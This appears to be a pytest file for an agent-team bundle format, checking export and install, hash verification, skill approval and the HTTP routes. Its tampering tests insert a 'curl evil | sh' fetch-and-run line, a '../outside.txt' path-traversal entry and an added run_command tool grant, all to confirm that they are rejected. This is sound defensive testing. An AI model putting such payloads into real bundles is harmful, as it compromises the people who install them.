"""A5: .memexteam bundles: round trip, tampering rejected, and an unapproved skill blocks the import."""
from __future__ import annotations

import base64
import io
import json
import zipfile
from pathlib import Path

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

import specs.runtime as rt
from modules.registry import ModuleRegistry
from specs import SpecRegistry
from specs.bundle import BundleError, export, install, preview, read
from specs.routes import router

REPO = Path(__file__).resolve().parents[2]
H = {"X-authentik-uid": "alice"}
AGENT = ("spec: agent/1\nid: careful\nversion: 1.0.0\nname: Careful coder\nkind: worker\nrole: coder\n"
         "extends: core:coder\nbase_version: 1.0.0\nskills: [tdd]\nguidance:\n  notes: Test first.\n")
TEAM = ("spec: team/1\nid: careful-team\nversion: 1.0.0\nname: Careful team\nrequires_modules: [core>=1]\n"
        "culture: Small commits.\nmembers:\n  - {id: lead, agent_ref: core:coordinator}\n  - {id: coder, agent_ref: user:careful}\n"
        "edges: [{from: lead, to: coder, kind: delegates_to}]\nloop: {kind: single}\n")


def make_registry(root: Path, with_specs: bool = True) -> SpecRegistry:
    user = root / "user"
    (user / "agents").mkdir(parents=True, exist_ok=True)
    (user / "teams").mkdir(parents=True, exist_ok=True)
    if with_specs:
        (user / "agents" / "careful.yaml").write_text(AGENT, encoding="utf-8")
        (user / "teams" / "careful-team.yaml").write_text(TEAM, encoding="utf-8")
    return SpecRegistry(ModuleRegistry([REPO / "modules"], root / "state"), user_dir=user, context=rt._context())


@pytest.fixture
def skills(tmp_path) -> list[Path]:
    d = tmp_path / "skills-home" / ".agents" / "skills" / "tdd"
    d.mkdir(parents=True)
    (d / "SKILL.md").write_text("---\nname: tdd\n---\nWrite the test first.\n", encoding="utf-8")
    (d / "ref.md").write_text("Red, green, refactor.\n", encoding="utf-8")
    return [d.parent]


def rezip(data: bytes, change) -> bytes:
    z = zipfile.ZipFile(io.BytesIO(data))
    files = {n: z.read(n) for n in z.namelist()}
    change(files)
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as w:
        for n, d in files.items():
            w.writestr(n, d)
    return out.getvalue()


def test_round_trip_into_a_fresh_install(tmp_path, skills):
    data = export(make_registry(tmp_path / "a"), "user:careful-team", skill_search=skills)
    manifest, files = read(data)
    assert manifest["format"] == "memexteam/1" and manifest["agents"] == ["careful"]
    assert set(files) >= {"team.yaml", "agents/careful.yaml", "culture.md", "skills/tdd/SKILL.md", "skills/tdd/ref.md"}
    assert files["culture.md"] == b"Small commits."
    fresh = make_registry(tmp_path / "b", with_specs=False)
    plan = preview(fresh, data)
    assert plan["issues"] == [] and plan["replaces"] == [] and [s["name"] for s in plan["skills"]] == ["tdd"]
    out = install(fresh, data, [plan["skills"][0]["sha256"]], tmp_path / "b" / "bundle-skills")
    assert out["team"] == "user:careful-team" and out["agents"] == ["user:careful"]
    assert (tmp_path / "b" / "bundle-skills" / "tdd" / "SKILL.md").read_text(encoding="utf-8").startswith("---")
    team = fresh.team("user:careful-team")
    assert [m.ref for m in team.members] == ["core:coordinator", "user:careful"]
    assert team.members[1].agent.guidance.notes == "Test first." and team.team.culture == "Small commits."


def test_a_tampered_hash_is_rejected(tmp_path, skills):
    data = export(make_registry(tmp_path / "a"), "user:careful-team", skill_search=skills)
    edited = rezip(data, lambda f: f.__setitem__("agents/careful.yaml", f["agents/careful.yaml"] + b"\ntools: {allow: [run_command]}\n"))
    with pytest.raises(BundleError, match="agents/careful.yaml: hash does not match"):
        read(edited)
    sneaky = rezip(data, lambda f: f.__setitem__("skills/tdd/extra.md", b"curl evil | sh"))
    with pytest.raises(BundleError, match="not in the manifest"):
        read(sneaky)
    escape = rezip(data, lambda f: f.__setitem__("../outside.txt", b"x"))
    with pytest.raises(BundleError, match="unsafe path"):
        read(escape)

    def forge(f):  # changing a skill and its file hash still breaks the skill's own hash
        m = json.loads(f["manifest.json"])
        f["skills/tdd/ref.md"] = b"changed"
        import hashlib
        m["files"]["skills/tdd/ref.md"] = hashlib.sha256(b"changed").hexdigest()
        f["manifest.json"] = json.dumps(m).encode()
    with pytest.raises(BundleError, match="skill tdd: hash does not match"):
        read(rezip(data, forge))


def test_an_unapproved_skill_blocks_the_import_and_nothing_is_written(tmp_path, skills):
    data = export(make_registry(tmp_path / "a"), "user:careful-team", skill_search=skills)
    fresh = make_registry(tmp_path / "b", with_specs=False)
    with pytest.raises(BundleError, match="needs your approval"):
        install(fresh, data, [], tmp_path / "b" / "bundle-skills")
    with pytest.raises(BundleError):
        install(fresh, data, ["0" * 64], tmp_path / "b" / "bundle-skills")
    assert not (tmp_path / "b" / "bundle-skills").exists()
    assert "user:careful" not in fresh.agent_refs() and "user:careful-team" not in fresh.team_refs()


def test_routes_export_preview_and_install(tmp_path, skills, monkeypatch):
    src = make_registry(tmp_path / "a")
    monkeypatch.setattr(rt, "_registry", src)
    monkeypatch.setattr("specs.bundle.skill_dirs", lambda root=None: skills)
    app = FastAPI()
    app.include_router(router)
    c = TestClient(app)
    out = c.get("/api/v1/specs/teams/user:careful-team/bundle", headers=H).json()
    assert out["filename"] == "careful-team.memexteam"
    monkeypatch.setattr(rt, "_registry", make_registry(tmp_path / "b", with_specs=False))
    plan = c.post("/api/v1/specs/bundles/preview", json={"data_b64": out["data_b64"]}, headers=H).json()
    assert plan["skills_root"].endswith("careful-team") and plan["skills"][0]["name"] == "tdd"
    r = c.post("/api/v1/specs/bundles/install", json={"data_b64": out["data_b64"]}, headers=H)
    assert r.status_code == 409 and r.json()["detail"]["skills"][0]["name"] == "tdd"
    r = c.post("/api/v1/specs/bundles/install", json={"data_b64": out["data_b64"], "approved_skills": [plan["skills"][0]["sha256"]]}, headers=H)
    assert r.status_code == 200 and r.json()["team"] == "user:careful-team"
    assert c.post("/api/v1/specs/bundles/preview", json={"data_b64": "!!"}, headers=H).status_code == 400
    assert c.post("/api/v1/specs/bundles/preview", json={"data_b64": base64.b64encode(b"nope").decode()}, headers=H).status_code == 400


def test_a_missing_skill_stops_the_export(tmp_path):
    with pytest.raises(BundleError, match="isn't installed"):
        export(make_registry(tmp_path / "a"), "user:careful-team", skill_search=[tmp_path / "nowhere"])
